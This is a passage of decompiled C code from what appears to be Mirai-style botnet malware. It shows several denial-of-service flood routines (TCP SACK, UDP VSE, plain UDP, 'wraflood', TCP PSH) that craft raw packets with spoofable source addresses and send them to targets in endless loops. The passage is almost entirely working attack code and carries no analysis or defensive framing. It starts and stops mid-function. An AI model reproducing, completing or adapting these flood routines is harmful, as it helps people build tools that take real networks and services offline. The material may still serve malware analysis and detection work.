    local_58.sa_data._0_2_ = sVar8;
    bind(__fd,&local_58,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      iVar1 = *(int *)(param_2 + 1);
      uVar6 = rand_next();
      *(uint *)(param_2->sa_data + 2) = (uVar6 >> ((byte)param_2[1].sa_data[2] & 0x3f)) + iVar1;
    }
    iVar11 = iVar11 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  _restgpr_17_x();
  return;
}

// ---- attack_tcpsack @ 10002e5c ----

void attack_tcpsack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  void *__buf;
  void *pvVar1;
  undefined1 uVar18;
  short sVar8;
  undefined1 uVar19;
  char cVar20;
  short sVar9;
  short sVar10;
  uint uVar2;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  ushort uVar14;
  ushort uVar15;
  int iVar3;
  int __fd;
  int iVar4;
  uint uVar5;
  undefined4 uVar6;
  undefined2 uVar16;
  undefined1 *puVar7;
  ushort uVar17;
  sockaddr *__addr;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte bVar21;
  byte in_cr3;
  byte bVar22;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  int local_68 [4];
  int local_58;
  undefined4 local_54;
  uint local_4c;
  
  local_4c = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar1 = calloc(param_1,4);
  uVar18 = attack_get_opt_int(param_3,param_4,2,0);
  sVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar19 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar20 = attack_get_opt_int(param_3,param_4,5,1);
  sVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar10 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_58 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0xd,0);
  local_54 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar15 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar3 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_100be8a8);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_68[0] = 1;
    iVar4 = setsockopt(__fd,0,3,local_68,4);
    if (iVar4 != -1) {
      local_68[0] = 0;
      while( true ) {
        if ((int)param_1 <= local_68[0]) break;
        rand();
        iVar4 = local_68[0];
        puVar7 = (undefined1 *)calloc(0xffff,1);
        *(undefined1 **)((int)pvVar1 + iVar4 * 4) = puVar7;
        *puVar7 = 0x45;
        puVar7[1] = uVar18;
        *(undefined2 *)(puVar7 + 2) = 0x3c;
        *(short *)(puVar7 + 4) = sVar8;
        puVar7[8] = uVar19;
        if (cVar20 != '\0') {
          *(undefined2 *)(puVar7 + 6) = 0x4000;
        }
        puVar7[9] = 6;
        *(int *)(puVar7 + 0xc) = iVar3;
        *(short *)(puVar7 + 0x14) = sVar9;
        *(short *)(puVar7 + 0x16) = sVar10;
        *(undefined4 *)(puVar7 + 0x10) = *(undefined4 *)(param_2 + iVar4 * 0x18 + 0x10);
        *(uint *)(puVar7 + 0x18) = uVar2 & 0xffff;
        *(ushort *)(puVar7 + 0x20) =
             (uVar11 & 1) << 5 | 0xa000 | (uVar12 & 1) << 4 | (uVar13 & 1) << 3 |
             ((ushort)local_54 & 1) << 2 | (uVar14 & 1) << 1 | uVar15 & 1 |
             *(ushort *)(puVar7 + 0x20) & 0xfc0;
        *(undefined2 *)(puVar7 + 0x28) = 0x204;
        uVar17 = rand_next();
        *(undefined4 *)(puVar7 + 0x2c) = 0x402080a;
        *(ushort *)(puVar7 + 0x2a) = (uVar17 & 0xf) + 0x578;
        uVar6 = rand_next();
        *(undefined4 *)(puVar7 + 0x34) = 0;
        *(undefined4 *)(puVar7 + 0x30) = uVar6;
        *(undefined4 *)(puVar7 + 0x38) = 0x1030306;
        local_68[0] = local_68[0] + 1;
      }
      bVar22 = (sVar9 == -1) << 1;
      bVar21 = (sVar10 == -1) << 1;
      do {
        for (local_68[0] = 0; local_68[0] < (int)param_1; local_68[0] = local_68[0] + 1) {
          __buf = *(void **)((int)pvVar1 + local_68[0] * 4);
          iVar4 = param_2 + local_68[0] * 0x18;
          if (*(byte *)(iVar4 + 0x14) < 0x20) {
            iVar4 = *(int *)(iVar4 + 0x10);
            uVar5 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar5 >> (*(byte *)(param_2 + local_68[0] * 0x18 + 0x14) & 0x3f)) + iVar4;
          }
          if (iVar3 == -1) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar6;
          }
          if (sVar8 == -1) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar16;
          }
          if ((bool)(bVar22 >> 1 & 1)) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar16;
          }
          if ((bool)(bVar21 >> 1 & 1)) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar16;
          }
          if (uVar2 == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar6;
          }
          if (local_58 == 0xffff) {
            uVar6 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar6;
          }
          if ((uVar11 & 0xff) != 0) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar16;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar16 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar16;
          uVar16 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x28,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar16;
          __addr = (sockaddr *)(param_2 + local_68[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  _restgpr_14_x();
  return;
}

// ---- attack_udp_vse @ 100032f8 ----

void attack_udp_vse(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  void *__buf;
  undefined *puVar2;
  void *pvVar3;
  undefined1 uVar12;
  short sVar8;
  undefined1 uVar13;
  char cVar14;
  short sVar9;
  short sVar10;
  undefined4 uVar4;
  int __fd;
  int iVar5;
  uint uVar6;
  undefined2 uVar11;
  undefined1 *puVar7;
  sockaddr *__addr;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte bVar15;
  byte in_cr3;
  byte bVar16;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  int local_58;
  int local_54 [4];
  uint local_44;
  
  local_44 = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar3 = calloc(param_1,4);
  uVar12 = attack_get_opt_int(param_3,param_4,2,0);
  sVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar14 = attack_get_opt_int(param_3,param_4,5,0);
  sVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar10 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(2);
  uVar4 = table_retrieve_val(2,&local_58);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_54[0] = 1;
    iVar5 = setsockopt(__fd,0,3,local_54,4);
    if (iVar5 != -1) {
      iVar5 = 0;
      while( true ) {
        if ((int)param_1 <= iVar5) break;
        local_54[0] = iVar5;
        puVar7 = (undefined1 *)calloc(0x80,1);
        *(undefined1 **)((int)pvVar3 + iVar5 * 4) = puVar7;
        *puVar7 = 0x45;
        puVar7[1] = uVar12;
        *(short *)(puVar7 + 2) = (short)local_58 + 0x20;
        *(short *)(puVar7 + 4) = sVar8;
        puVar7[8] = uVar13;
        if (cVar14 != '\0') {
          *(undefined2 *)(puVar7 + 6) = 0x4000;
        }
        puVar2 = PTR_LOCAL_ADDR_100be8a8;
        puVar7[9] = 0x11;
        *(short *)(puVar7 + 0x14) = sVar9;
        *(short *)(puVar7 + 0x16) = sVar10;
        uVar1 = *(undefined4 *)puVar2;
        *(undefined4 *)(puVar7 + 0x1c) = 0xffffffff;
        *(undefined4 *)(puVar7 + 0xc) = uVar1;
        *(undefined4 *)(puVar7 + 0x10) = *(undefined4 *)(param_2 + iVar5 * 0x18 + 0x10);
        *(short *)(puVar7 + 0x18) = (short)local_58 + 0xc;
        util_memcpy(puVar7 + 0x20,uVar4);
        iVar5 = local_54[0] + 1;
      }
      bVar15 = (sVar10 == -1) << 1;
      bVar16 = (sVar9 == -1) << 1;
      do {
        for (local_54[0] = 0; local_54[0] < (int)param_1; local_54[0] = local_54[0] + 1) {
          __buf = *(void **)((int)pvVar3 + local_54[0] * 4);
          iVar5 = param_2 + local_54[0] * 0x18;
          if (*(byte *)(iVar5 + 0x14) < 0x20) {
            iVar5 = *(int *)(iVar5 + 0x10);
            uVar6 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar6 >> (*(byte *)(param_2 + local_54[0] * 0x18 + 0x14) & 0x3f)) + iVar5;
          }
          if (sVar8 == -1) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar11;
          }
          if ((bool)(bVar16 >> 1 & 1)) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar11;
          }
          if ((bool)(bVar15 >> 1 & 1)) {
            uVar11 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar11;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar11 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar11;
          uVar11 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                   local_58 + 0xc);
          *(undefined2 *)((int)__buf + 0x1a) = uVar11;
          __addr = (sockaddr *)(param_2 + local_54[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,local_58 + 0x20,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  _restgpr_16_x();
  return;
}

// ---- attack_udp_plain @ 100035fc ----

void attack_udp_plain(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  void *pvVar2;
  void *pvVar3;
  short sVar7;
  short sVar8;
  uint uVar4;
  char cVar10;
  void *pvVar5;
  short sVar9;
  int __fd;
  uint uVar6;
  int iVar11;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte in_cr3;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  sockaddr local_58;
  uint local_44;
  
  local_44 = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar2 = calloc(param_1,4);
  pvVar3 = calloc(param_1,4);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,0,0x1000);
  cVar10 = attack_get_opt_int(param_3,param_4,1,1);
  memset(&local_58,0,0x10);
  if (sVar8 == -1) {
    sVar8 = rand_next();
  }
  iVar11 = 0;
  while( true ) {
    if ((int)param_1 <= iVar11) {
      do {
        for (iVar11 = 0; iVar11 != param_1 << 2; iVar11 = iVar11 + 4) {
          pvVar5 = *(void **)((int)pvVar2 + iVar11);
          if (cVar10 != '\0') {
            rand_str(pvVar5,uVar4 & 0xffff);
          }
          send(*(int *)((int)pvVar3 + iVar11),pvVar5,uVar4 & 0xffff,0x4000);
        }
      } while( true );
    }
    pvVar5 = calloc(0xffff,1);
    *(void **)((int)pvVar2 + iVar11 * 4) = pvVar5;
    sVar9 = sVar7;
    if (sVar7 == -1) {
      sVar9 = rand_next();
    }
    *(short *)param_2->sa_data = sVar9;
    __fd = socket(2,2,0x11);
    *(int *)((int)pvVar3 + iVar11 * 4) = __fd;
    if (__fd == -1) break;
    local_58.sa_family = 2;
    local_58.sa_data[2] = '\0';
    local_58.sa_data[3] = '\0';
    local_58.sa_data[4] = '\0';
    local_58.sa_data[5] = '\0';
    local_58.sa_data._0_2_ = sVar8;
    bind(__fd,&local_58,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      iVar1 = *(int *)(param_2 + 1);
      uVar6 = rand_next();
      *(uint *)(param_2->sa_data + 2) = (uVar6 >> ((byte)param_2[1].sa_data[2] & 0x3f)) + iVar1;
    }
    iVar11 = iVar11 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  _restgpr_16_x();
  return;
}

// ---- attack_wraflood @ 10003804 ----

void attack_wraflood(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  void *__buf;
  undefined *puVar2;
  void *pvVar3;
  undefined1 uVar17;
  short sVar13;
  uint uVar4;
  char cVar18;
  short sVar14;
  short sVar15;
  uint uVar5;
  byte bVar19;
  byte bVar20;
  byte bVar21;
  byte bVar22;
  byte bVar23;
  int iVar6;
  int __fd;
  int iVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  undefined2 uVar16;
  undefined4 uVar11;
  undefined1 *puVar12;
  sockaddr *__addr;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte in_cr3;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  undefined4 auStack_d8 [11];
  undefined4 auStack_ac [9];
  undefined4 local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined4 local_78;
  undefined4 local_74;
  undefined1 local_70;
  int local_6c;
  int local_68;
  undefined4 local_64;
  int local_60;
  uint local_4c;
  
  local_4c = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  rand_init();
  pvVar3 = calloc(param_1,4);
  uVar17 = attack_get_opt_int(param_3,param_4,2,0);
  sVar13 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar18 = attack_get_opt_int(param_3,param_4,5,0);
  sVar14 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar15 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar5 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_68 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar19 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar20 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar21 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar22 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_64 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar23 = attack_get_opt_int(param_3,param_4,0x10,0);
  attack_get_opt_int(param_3,param_4,1,0);
  iVar6 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_100be8a8);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_6c = 1;
    iVar7 = setsockopt(__fd,0,3,&local_6c,4);
    if (iVar7 != -1) {
      for (local_6c = 0; local_6c < (int)param_1; local_6c = local_6c + 1) {
        local_60 = local_6c;
        puVar12 = (undefined1 *)calloc(0x5e6,1);
        puVar12[1] = uVar17;
        *(undefined1 **)((int)pvVar3 + local_60 * 4) = puVar12;
        *puVar12 = 0x45;
        *(undefined2 *)(puVar12 + 2) = 0x40;
        *(undefined2 *)(puVar12 + 6) = 0x4000;
        *(short *)(puVar12 + 4) = sVar13;
        if ((uVar4 & 0xff) == 0) {
          uVar4 = rand_next();
          uVar4 = uVar4 % 0x1f + 100;
        }
        puVar12[8] = (char)uVar4;
        if (cVar18 != '\0') {
          *(undefined2 *)(puVar12 + 6) = 0x4000;
        }
        puVar2 = PTR_DAT_100be8ac;
        puVar12[9] = 6;
        *(int *)(puVar12 + 0xc) = iVar6;
        *(short *)(puVar12 + 0x14) = sVar14;
        *(short *)(puVar12 + 0x16) = sVar15;
        *(undefined4 *)(puVar12 + 0x10) = *(undefined4 *)(param_2 + local_6c * 0x18 + 0x10);
        *(uint *)(puVar12 + 0x18) = uVar5 & 0xffff;
        puVar12[0x21] =
             (bVar20 & 1) << 4 | (bVar19 & 1) << 5 | (bVar21 & 1) << 3 | (bVar22 & 1) << 2 |
             ((byte)local_64 & 1) << 1 | bVar23 & 1 | puVar12[0x21] & 0xc0;
        memcpy(auStack_d8,puVar2 + 0x7c,0x2c);
        local_84 = *(undefined4 *)(puVar2 + 0xac);
        local_80 = *(undefined4 *)(puVar2 + 0xb0);
        local_7c = *(undefined4 *)(puVar2 + 0xb4);
        local_88 = *(undefined4 *)(puVar2 + 0xa8);
        local_78 = *(undefined4 *)(puVar2 + 0xb8);
        local_74 = *(undefined4 *)(puVar2 + 0xbc);
        local_70 = puVar2[0xc0];
        memcpy(auStack_ac,puVar2 + 0xc4,0x24);
        uVar8 = rand_next();
        local_88 = CONCAT31(local_88._0_3_,(char)auStack_ac[uVar8 % 9]);
        uVar8 = rand_next();
        local_84 = CONCAT31(local_84._0_3_,(char)(uVar8 % 6) + '\x06');
        uVar8 = rand_next();
        local_7c = CONCAT13((char)(uVar8 % 0xfa) + '\x01',local_7c._1_3_);
        uVar8 = rand_next();
        local_7c._1_3_ = CONCAT12((char)(uVar8 % 0xfa) + '\x01',local_7c._2_2_);
        uVar8 = rand_next();
        local_7c._2_2_ = CONCAT11((char)(uVar8 % 0xfa) + '\x01',(undefined1)local_7c);
        uVar8 = rand_next();
        local_7c = CONCAT31(local_7c._0_3_,(char)uVar8 + (char)(uVar8 / 0xfa) * '\x06' + '\x01');
        uVar8 = rand_next();
        *(undefined4 *)(puVar12 + 0x3c) = local_74;
        *(undefined4 *)(puVar12 + 0x34) = local_7c;
        *(undefined4 *)(puVar12 + 0x28) = local_88;
        *(undefined4 *)(puVar12 + 0x2c) = local_84;
        *(undefined4 *)(puVar12 + 0x30) = local_80;
        *(undefined4 *)(puVar12 + 0x38) = local_78;
        *(short *)(puVar12 + 0x22) = (short)auStack_d8[uVar8 % 0xb];
        *(ushort *)(puVar12 + 0x20) = *(ushort *)(puVar12 + 0x20) & 0xfff | 0xb000;
      }
      bVar19 = (sVar14 == -1) << 1;
      bVar20 = (sVar15 == -1) << 1;
      do {
        local_6c = 0;
        bVar1 = local_68 == 0xffff;
        while( true ) {
          if ((int)param_1 <= local_6c) break;
          __buf = *(void **)((int)pvVar3 + local_6c * 4);
          iVar7 = param_2 + local_6c * 0x18;
          if (*(byte *)(iVar7 + 0x14) < 0x20) {
            iVar7 = *(int *)(iVar7 + 0x10);
            uVar4 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar4 >> (*(byte *)(param_2 + local_6c * 0x18 + 0x14) & 0x3f)) + iVar7;
          }
          if (iVar6 == -1) {
            uVar4 = rand_next();
            uVar8 = rand_next();
            uVar9 = rand_next();
            uVar10 = rand_next();
            *(uint *)((int)__buf + 0xc) =
                 uVar10 & 0xff | uVar9 & 0xff00 | uVar4 & 0xff000000 | uVar8 & 0xff0000;
          }
          if (sVar13 == -1) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar16;
          }
          if ((bool)(bVar19 >> 1 & 1)) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar16;
          }
          if ((bool)(bVar20 >> 1 & 1)) {
            uVar16 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar16;
          }
          if (uVar5 == 0xffff) {
            uVar11 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar11;
          }
          if (bVar1) {
            uVar11 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar11;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar16 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar16;
          uVar16 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2c,0x2c);
          *(undefined2 *)((int)__buf + 0x24) = uVar16;
          __addr = (sockaddr *)(param_2 + local_6c * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x40,0x4000,__addr,0x10);
          local_6c = local_6c + 1;
        }
      } while( true );
    }
    close(__fd);
  }
  _restgpr_14_x();
  return;
}

// ---- attack_tcppsh @ 10003e24 ----

void attack_tcppsh(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  void *__buf;
  void *pvVar2;
  undefined1 uVar18;
  short sVar10;
  undefined1 uVar19;
  char cVar20;
  short sVar11;
  short sVar12;
  uint uVar3;
  ushort uVar13;
  ushort uVar14;
  ushort uVar15;
  ushort uVar16;
  int iVar4;
  int iVar5;
  int __fd;
  int iVar6;
  uint uVar7;
  undefined4 uVar8;
  undefined2 uVar17;
  undefined1 *puVar9;
  sockaddr *__addr;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte bVar21;
  byte in_cr3;
  byte bVar22;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  int local_78 [4];
  int local_68;
  undefined4 local_64;
  undefined4 local_60;
  undefined4 local_5c;
  int local_58;
  uint local_4c;
  
  local_4c = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar2 = calloc(param_1,4);
  uVar18 = attack_get_opt_int(param_3,param_4,2,0);
  sVar10 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar19 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar20 = attack_get_opt_int(param_3,param_4,5,0);
  sVar11 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar12 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  local_68 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar15 = attack_get_opt_int(param_3,param_4,0xd,1);
  local_64 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_60 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar16 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar4 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  local_5c = attack_get_opt_int(param_3,param_4,1,1);
  iVar5 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_100be8a8);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_78[0] = 1;
    iVar6 = setsockopt(__fd,0,3,local_78,4);
    if (iVar6 != -1) {
      local_78[0] = 0;
      while( true ) {
        if ((int)param_1 <= local_78[0]) break;
        local_58 = local_78[0];
        puVar9 = (undefined1 *)calloc(0x5b2,1);
        puVar9[1] = uVar18;
        *(undefined1 **)((int)pvVar2 + local_58 * 4) = puVar9;
        *puVar9 = 0x45;
        *(short *)(puVar9 + 2) = (short)iVar4 + 0x28;
        *(short *)(puVar9 + 4) = sVar10;
        puVar9[8] = uVar19;
        if (cVar20 != '\0') {
          *(undefined2 *)(puVar9 + 6) = 0x4000;
        }
        puVar9[9] = 6;
        *(int *)(puVar9 + 0xc) = iVar5;
        *(short *)(puVar9 + 0x14) = sVar11;
        *(short *)(puVar9 + 0x16) = sVar12;
        *(undefined4 *)(puVar9 + 0x10) = *(undefined4 *)(param_2 + local_58 * 0x18 + 0x10);
        *(uint *)(puVar9 + 0x18) = uVar3 & 0xffff;
        *(ushort *)(puVar9 + 0x20) =
             (uVar13 & 1) << 5 | 0xa000 | (uVar14 & 1) << 4 | (uVar15 & 1) << 3 |
             ((ushort)local_64 & 1) << 2 | ((ushort)local_60 & 1) << 1 | uVar16 & 1 |
             *(ushort *)(puVar9 + 0x20) & 0xfc0;
        iVar6 = rand();
        *(short *)(puVar9 + 0x22) = (short)iVar6 + (short)(iVar6 / 0xffff);
        local_78[0] = local_78[0] + 1;
      }
      bVar1 = (char)local_5c != '\0';
      bVar22 = (sVar11 == -1) << 1;
      bVar21 = (sVar12 == -1) << 1;
      do {
        local_78[0] = 0;
        while( true ) {
          if ((int)param_1 <= local_78[0]) break;
          __buf = *(void **)((int)pvVar2 + local_78[0] * 4);
          iVar6 = param_2 + local_78[0] * 0x18;
          if (*(byte *)(iVar6 + 0x14) < 0x20) {
            iVar6 = *(int *)(iVar6 + 0x10);
            uVar7 = rand_next();
            *(uint *)((int)__buf + 0x10) =
                 (uVar7 >> (*(byte *)(param_2 + local_78[0] * 0x18 + 0x14) & 0x3f)) + iVar6;
          }
          if (iVar5 == -1) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar8;
          }
          if (sVar10 == -1) {
            uVar17 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar17;
          }
          if ((bool)(bVar22 >> 1 & 1)) {
            uVar17 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar17;
          }
          if ((bool)(bVar21 >> 1 & 1)) {
            uVar17 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar17;
          }
          if (uVar3 == 0xffff) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar8;
          }
          if (local_68 == 0xffff) {
            uVar8 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar8;
          }
          if (bVar1) {
            rand_str((int)__buf + 0x28,iVar4);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar17 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar17;
          uVar17 = checksum_tcpudp(__buf,(int)__buf + 0x14,iVar4 + 0x14U & 0xffff,iVar4 + 0x14U);
          *(undefined2 *)((int)__buf + 0x24) = uVar17;
          __addr = (sockaddr *)(param_2 + local_78[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar4 + 0x28,0x4000,__addr,0x10);
          local_78[0] = local_78[0] + 1;
        }
      } while( true );
    }
    close(__fd);
  }
  _restgpr_14_x();
  return;
}

// ---- attack_udp_custom @ 100042dc ----

void attack_udp_custom(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  void *pvVar2;
  void *pvVar3;
  short sVar9;
  short sVar10;
  size_t sVar4;
  uint uVar5;
  ushort uVar11;
  char *__s;
  byte bVar12;
  uint uVar6;
  void *pvVar7;
  int iVar8;
  char *__buf;
  short sVar13;
  int iVar14;
  uint uVar15;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte bVar16;
  byte in_cr3;
  byte bVar17;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  sockaddr local_68;
  undefined4 local_58;
  uint local_4c;
  
  local_4c = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  pvVar2 = calloc(param_1,4);
  pvVar3 = calloc(param_1,4);
  sVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar10 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar4 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar5 = attack_get_opt_int(param_3,param_4,0x1b,1);
  uVar11 = attack_get_opt_int(param_3,param_4,0x1c,1);
